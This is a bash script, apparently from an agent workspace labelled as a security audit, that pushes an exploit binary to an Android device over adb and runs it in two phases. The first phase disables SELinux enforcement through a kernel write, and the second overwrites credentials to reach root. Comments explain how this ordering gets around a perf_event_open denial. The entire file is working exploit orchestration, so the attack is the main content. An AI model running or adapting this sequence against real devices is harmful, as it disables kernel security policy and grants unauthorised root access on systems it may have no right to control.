#!/usr/bin/env bash
# Two-phase validation, SHELL domain (uid 2000, u:r:shell:s0).
#
# Hypothesis under test
# ---------------------
# The app domain CAN land W1 (a16: "store bytes: 00 c1 f8" -> "/sys/fs/selinux/enforce"
# read 0, Steve saw permissive on the watch).  What kills it afterwards is W2/W3,
# and the reason the app's W2 is worse than the shell's is that before W1 lands
# `perf_event_open` is denied, so the owner pool collapses to init_task -- and
# init_task's PI tree can only be walked once.
#
# Once W1 has landed the policy is off, so perf_event_open works.  That makes a
# two-invocation sequence strictly better than one:
#     phase A:  payload --w1-only        (turn SELinux off, then exit cleanly)
#     phase B:  payload with SKIP_W1=1   (owner pool is now REAL tasks)
#
# This script proves the sequence works in the shell domain first, per Steve's
# rule that any logic/flow change must be validated there before it goes into
# the app.
export MSYS_NO_PATHCONV=1
set -u
W="E:/Users/Documents/Agent Workspace/security-audit/work"
TAG="${1:?usage: two-phase.sh <tag> [runner]}"
RUNNER="${2:-$W/gl234}"
D=/data/local/tmp/gls

adb shell "mkdir -p $D /data/local/tmp/jailbreak" >/dev/null 2>&1
adb push "$RUNNER" $D/libghostlock64.so >/dev/null 2>&1
adb shell "chmod 755 $D/libghostlock64.so" >/dev/null 2>&1

COMMON="cd $D && GHOSTLOCK_HOME=/data/local/tmp \
GHOSTLOCK_STATUS_FILE=/data/local/tmp/jailbreak/status \
GHOSTLOCK_PAYLOAD_LOG=/data/local/tmp/jailbreak/payload.log \
GHOSTLOCK_CORE=3 GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_LEAKS=6"

echo "[A] enforce_before=$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r') uptime=$(adb shell 'cat /proc/uptime' | tr -d '\r' | awk '{print $1}')"
adb shell "$COMMON ./libghostlock64.so --w1-only" > "$W/tp-$TAG-A.log" 2>&1
echo "[A] rc=$? enforce_after=$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r')"
grep -aE "Write 1 complete|w1-only|Write 1 failed" "$W/tp-$TAG-A.log" | sed 's/^\[\*\] //;s/^\[-\] //;s/^\[+\] //' | tail -4

if [ "$(adb shell 'cat /sys/fs/selinux/enforce' 2>/dev/null | tr -d '\r')" != "0" ]; then
  echo "[A] FAILED: SELinux still enforcing -- two-phase cannot help"
  exit 3
fi

echo "[B] starting with SKIP_W1=1 (perf_event_open should now succeed)"
adb shell "$COMMON GHOSTLOCK_SKIP_W1=1 GHOSTLOCK_FORCE_W1=0 ./libghostlock64.so" > "$W/tp-$TAG-B.log" 2>&1
echo "[B] rc=$?"
grep -aE "owner pool:|perf_event_open failed|task override|W2: cred attempt|W2b|cred pair|child is root|exploit complete|Write 2|temporary root|doors open|magisk" "$W/tp-$TAG-B.log" | sed 's/^\[\*\] //;s/^\[-\] //;s/^\[+\] //' | head -20
